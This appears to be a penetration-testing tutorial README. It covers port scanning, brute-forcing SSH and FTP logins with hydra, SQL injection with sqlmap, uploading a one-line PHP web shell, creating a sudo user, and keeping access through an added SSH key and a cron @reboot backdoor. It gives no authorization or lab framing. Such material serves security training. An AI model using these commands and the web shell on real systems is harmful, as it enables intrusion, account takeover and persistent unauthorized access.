# Attacking-open-Ports-and-Creating-Users
Learn to identify, exploit open ports, and create user accounts on target systems. This repo offers detailed walkthroughs and tools for network scanning, service enumeration, and exploitation using Nmap, Hydra, and Metasploit. Perfect for penetration testers and security enthusiasts.
````markdown name=Walkthrough.md
# Walkthrough: Attacking Open Ports and Creating a User

## Introduction

This walkthrough guides you through the process of scanning open ports on a network, enumerating and exploiting services, and creating a new user on the target system.

---

## Step 1: Scan for Open Ports

### Using Nmap

1. Open a terminal on your Kali Linux machine.
2. Scan all TCP ports on the target:
   ```bash
   nmap -sS -p- <target_ip>
   ```
   - `-sS`: TCP SYN scan.
   - `-p-`: Scan all 65535 ports.
   - `<target_ip>`: Replace with the target IP address.

#### Identify Open Ports

- Review the Nmap output to identify open ports and running services.

---

## Step 2: Enumerate Services

### Service Version Detection

1. Detect service versions:
   ```bash
   nmap -sV <target_ip>
   ```
   - `-sV`: Probe open ports for service/version info.

### Banner Grabbing

1. Grab service banners using Netcat:
   ```bash
   nc <target_ip> <port>
   ```
   - Replace `<target_ip>` and `<port>` with the target IP and port number.

---

## Step 3: Exploit Open Ports

### SSH (Port 22)

#### Brute Force Attack

```bash
hydra -l root -P /path/to/password/list.txt ssh://<target_ip>
```
- Replace `/path/to/password/list.txt` with your password list path.

#### Exploit Weak SSH Configurations

- Use tools like `Metasploit` to exploit vulnerabilities.

### HTTP/HTTPS (Port 80/443)

#### Directory Brute Force

```bash
dirb http://<target_ip>
```

#### SQL Injection

- Exploit SQL injection vulnerabilities with `sqlmap`:
  ```bash
  sqlmap -u "http://<target_ip>/vulnerable_page.php?id=1" --dbs
  ```

### FTP (Port 21)

#### Brute Force Attack

```bash
hydra -l anonymous -P /path/to/password/list.txt ftp://<target_ip>
```

#### Exploit Anonymous Login

- If enabled, upload/download files using FTP.

---

## Step 4: Create a User

### SSH Access

1. Gain SSH access using obtained credentials.
2. Create a new user:
   ```bash
   sudo useradd -m newuser
   sudo passwd newuser
   ```
3. Add the user to the sudo group:
   ```bash
   sudo usermod -aG sudo newuser
   ```

### Web Shell

1. Upload a simple PHP web shell:
   ```php
   <?php system($_GET['cmd']); ?>
   ```
2. Access the shell:
   ```
   http://<target_ip>/path/to/webshell.php?cmd=whoami
   ```
3. Create a user via the web shell:
   ```
   http://<target_ip>/path/to/webshell.php?cmd=useradd -m newuser
   http://<target_ip>/path/to/webshell.php?cmd=passwd newuser
   ```

---

## Step 5: Persist Access

### SSH Keys

1. Add your SSH public key:
   ```bash
   echo "your_public_key" >> /home/newuser/.ssh/authorized_keys
   ```

### Cron Jobs

1. Edit crontab:
   ```bash
   crontab -e
   ```
2. Add a cron job to start your backdoor script at reboot:
   ```
   @reboot /path/to/backdoor_script.sh
   ```

---

## Additional Tips

- **Privilege Escalation**: Use tools like `LinPEAS` or `LinEnum` to check for escalation opportunities.
- **Post-Exploitation**: Use frameworks like `Metasploit` for post-exploitation activities.

---
````
